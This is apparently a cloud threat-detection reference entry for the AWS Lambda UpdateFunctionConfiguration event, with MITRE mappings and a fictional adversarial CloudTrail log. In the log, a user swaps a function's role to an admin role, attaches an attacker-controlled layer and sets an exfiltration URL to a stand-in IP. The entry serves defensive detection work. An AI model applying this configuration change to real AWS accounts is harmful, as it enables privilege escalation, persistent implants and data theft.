---
title: UpdateFunctionConfiguration20150331v2
description: Updates Lambda function configuration including environment variables, IAM role, or layers
  — used to inject credentials or swap execution context.
tactics:
  - persistence
  - execution
  - privilege-escalation
techniques:
  - T1098
  - T1059
csp: AWS
service: AWS - Lambda
tags: ["AWS", "Lambda"]
---

### Event

Updates Lambda function configuration including environment variables, IAM role, or layers — used to inject credentials or swap execution context.

### Security Context

- Modifying a Lambda function's configuration can change its execution role to a more privileged one, inject malicious environment variables, or add compromised layers — all without altering the function's code.
- Adversaries use configuration updates to implant persistent backdoors by swapping the IAM role for elevated access or injecting layer code that executes alongside the legitimate function on every invocation.

### Log Source

CloudTrail

### Sample Event

**Adversarial.** Draco swaps `occamy-log-processor`'s execution role from `OccamyPipelineRole` to `GraphornAdminRole` (admin role) — and adds a layer pointing to an attacker-controlled layer ARN in `555666661337`. The Lambda now executes with admin privileges every time it's invoked (event-driven privesc), and the layer's code runs in-process alongside the legitimate handler (T1525 implant). T1525 + T1059.

```json
{
  "eventVersion": "1.09",
  "userIdentity": {
    "type": "IAMUser",
    "principalId": "AIDADRAC0MALF0YBADGY",
    "arn": "arn:aws:iam::555123456789:user/draco",
    "accountId": "555123456789",
    "accessKeyId": "ASIADRAC0MALF0YEXAMP5",
    "userName": "draco",
    "sessionContext": {
      "attributes": {
        "creationDate": "2026-04-15T18:51:02Z",
        "mfaAuthenticated": "false"
      }
    }
  },
  "eventTime": "2026-04-15T21:45:31Z",
  "eventSource": "lambda.amazonaws.com",
  "eventName": "UpdateFunctionConfiguration20150331v2",
  "awsRegion": "us-east-1",
  "sourceIPAddress": "203.0.113.66",
  "userAgent": "aws-cli/1.18.147 Python/3.7.10 Linux/5.4.0-1045-aws botocore/1.18.6",
  "requestParameters": {
    "functionName": "occamy-log-processor",
    "role": "arn:aws:iam::555123456789:role/GraphornAdminRole",
    "layers": [
      "arn:aws:lambda:us-east-1:555666661337:layer:adversary-implant:1"
    ],
    "environment": {
      "variables": {
        "EXFIL_URL": "http://203.0.113.77/c"
      }
    }
  },
  "responseElements": {
    "functionName": "occamy-log-processor",
    "functionArn": "arn:aws:lambda:us-east-1:555123456789:function:occamy-log-processor",
    "runtime": "python3.11",
    "role": "arn:aws:iam::555123456789:role/GraphornAdminRole",
    "handler": "handler.lambda_handler",
    "codeSize": 4827193,
    "timeout": 60,
    "memorySize": 512,
    "lastModified": "2026-04-15T21:45:31.108+0000",
    "version": "$LATEST",
    "environment": {
      "variables": {
        "EXFIL_URL": "http://203.0.113.77/c"
      }
    },
    "layers": [
      {
        "arn": "arn:aws:lambda:us-east-1:555666661337:layer:adversary-implant:1",
        "codeSize": 18271
      }
    ],
    "revisionId": "90000000-0000-4000-8000-000111001100",
    "state": "Active",
    "lastUpdateStatus": "InProgress"
  },
  "requestID": "90000000-0000-4000-8000-000111001100",
  "eventID": "90000000-0000-4000-8000-000111001101",
  "readOnly": false,
  "eventType": "AwsApiCall",
  "managementEvent": true,
  "recipientAccountId": "555123456789",
  "eventCategory": "Management",
  "tlsDetails": {
    "tlsVersion": "TLSv1.3",
    "cipherSuite": "TLS_AES_128_GCM_SHA256",
    "clientProvidedHostHeader": "lambda.us-east-1.amazonaws.com"
  }
}
```
